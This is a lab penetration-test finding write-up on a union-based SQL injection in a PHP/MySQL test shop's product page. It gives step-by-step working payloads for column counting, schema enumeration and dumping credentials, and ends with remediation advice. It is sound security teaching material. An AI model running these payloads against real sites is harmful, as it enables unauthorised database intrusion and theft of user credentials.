# Finding 01 — Union-Based SQL Injection (VulnShop Product Page)

**Target:** VulnShop (local lab, PHP/MySQL)
**Endpoint:** `GET /product.php`
**CWE:** CWE-89 (SQL Injection)
**CVSS 3.1:** 7.5 — `AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:N/A:N`

## Summary

The `id` parameter on the product page is concatenated directly into a SQL query with no sanitization or parameterization, allowing a classic UNION-based extraction of the entire application database — including user credentials, roles, and sensitive-looking columns (`credit_card`, `api_token`) — via a single GET parameter.

---

## 1. Discovery

Started on the product page, `product.php?id=2`, and sent `id=2+1`. Since `+` decodes to a space in a URL, the server receives `id = "2 1"` — invalid SQL on its own. The app responded with a full syntax error that exposed the underlying query:

```sql
SELECT * FROM products WHERE id = 2 1 LIMIT 1
```

![Raw SQL syntax error exposing the underlying query](../evidence/01-vulnshop-union/01-syntax-error.png)

This single error revealed three things:
- Input goes straight into the query, unescaped
- `id` sits in a plain numeric context (no surrounding quotes)
- A `LIMIT 1` clause would need to be handled later

**Independent confirmation:** sent `id=2-1` and got back product #1 instead of product #2 — proof the value is evaluated arithmetically by the database, not just treated as text.

![Product rendering after id=2-1, confirming arithmetic evaluation](../evidence/01-vulnshop-union/02-arithmetic-confirmation.png)

## 2. Clearing the Trailing Clause

No quote needed closing, so neutralizing `LIMIT 1` just needed a comment:

```
GET /product.php?id=2--+
```

Rendered product #2 cleanly, with no error — confirmation that the comment approach worked and the path was clear to start building something more useful than a syntax probe.

![Product #2 rendering cleanly after the comment truncation](../evidence/01-vulnshop-union/03-comment-truncation.png)

## 3. Counting Columns

Walked `ORDER BY` upward:

```
ORDER BY 13   → clean
```

![ORDER BY 13 rendering with no error](../evidence/01-vulnshop-union/04-column-count-clean.png)

```
ORDER BY 14   → Unknown column '14' in 'order clause'
```

![ORDER BY 14 throwing the unknown column error that confirms the boundary](../evidence/01-vulnshop-union/05-column-count-error.png)

**13 columns.** (Since the query is `SELECT *` with no `JOIN`, this also implies the table itself has 13 columns.)

## 4. Locating the Reflection Point

Switched to `id=999` (nonexistent) so any text on the page could only come from the injected row:

```sql
UNION SELECT 1,2,3,4,5,6,7,8,9,10,11,12,13
```

Breadcrumb came back as `Home › 6 › 2`. Re-ran with a different number set to rule out coincidence — output shifted identically:

- **Column 2** → product title (rendered in multiple spots)
- **Column 6** → category

![Breadcrumb and product title showing the injected values reflected on the page](../evidence/01-vulnshop-union/06-reflection-point.png)

## 5. Pulling the Schema

```sql
UNION SELECT 1,database(),3,4,5,6,7,8,9,10,11,12,13
```
→ `vulnshop`

![Database name 'vulnshop' reflected via column 2](../evidence/01-vulnshop-union/07-database-name.png)

```sql
UNION SELECT 1,GROUP_CONCAT(table_name),3,4,5,6,7,8,9,10,11,12,13
FROM information_schema.tables WHERE table_schema=database()
```

Output was truncated (trailing comma, nothing after it — the signature of `GROUP_CONCAT` hitting its default length cap). Paged through the rest with `SUBSTRING(GROUP_CONCAT(...), offset, length)` across two more requests.

**Result: 47 tables**, including `users`, `api_keys`, `payments`, `otp_codes`, and `kyc_documents`.

![GROUP_CONCAT output listing the enumerated table names](../evidence/01-vulnshop-union/08-table-enumeration.png)

**`users` table columns:**
```
id, username, email, password, role, full_name, bio, avatar, address,
credit_card, api_token, is_active, created_at, store_credit, loyalty_points,
is_seller, email_verified, twofa_enabled, twofa_code, referral_code, plan,
cover_image, kyc_status, wallet_balance, supercoins, bnpl_limit, bnpl_used
```

## 6. Extracting Data

```sql
UNION SELECT 1,GROUP_CONCAT(username,0x3a,password,0x3a,role),3,4,5,6,7,8,9,10,11,12,13
FROM users
```

**Result (redacted):**
```
admin : <hash> : admin
alice : <hash> : user
bob   : <hash> : user
carol : <hash> : user
new   : <hash> : user
demo  : <hash> : user
```

All six accounts, every password hash, every role.

![Extracted username:password_hash:role list, redacted](../evidence/01-vulnshop-union/09-credential-extraction.png)

> **Note on hashes:** 32 hex characters, consistent with MD5, with no salt column anywhere in the schema. This is a format observation only — the hashes were not cracked or otherwise independently verified.

## 7. Sensitive Columns (Not Extracted)

The schema also exposed `credit_card` and `api_token` columns. These are noted as **architectural risks** (storing raw card numbers in the user table is a PCI-DSS violation) but were **not** extracted in this engagement — recorded as schema observations, not confirmed data exposure.

## Scope / What Was Not Done

- No data was modified — every request was read-only
- Only the `users` table was fully extracted; the remaining 46 tables were enumerated by name but not dumped

## Remediation

| Priority | Fix |
|---|---|
| **Critical** | Parameterized queries / prepared statements — closes the entire vulnerability class |
| High | Suppress raw SQL errors in production (the first error leaked the full query) |
| High | Move password hashing to a salted, slow algorithm (bcrypt/argon2) |
| High | Stop storing raw card numbers in the application database |

---
*Disclosed in a local lab environment. No production systems or real user data were involved.*
